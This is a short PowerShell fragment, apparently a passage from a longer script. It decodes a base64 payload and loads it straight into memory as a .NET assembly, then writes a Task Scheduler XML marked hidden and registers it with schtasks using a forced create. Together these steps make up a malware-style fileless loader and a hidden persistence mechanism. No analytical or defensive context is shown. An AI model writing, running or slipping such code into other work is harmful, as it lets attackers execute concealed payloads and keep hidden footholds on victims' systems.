$bytes = [System.Convert]::FromBase64String($payload)
[System.Reflection.Assembly]::Load($bytes)
$xml = '<?xml version="1.0" encoding="UTF-16"?><Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Settings><Hidden>true</Hidden></Settings></Task>'
Set-Content -LiteralPath $xmlPath -Value $xml -Encoding Unicode
schtasks.exe /Create /F /TN $name /XML $xmlPath
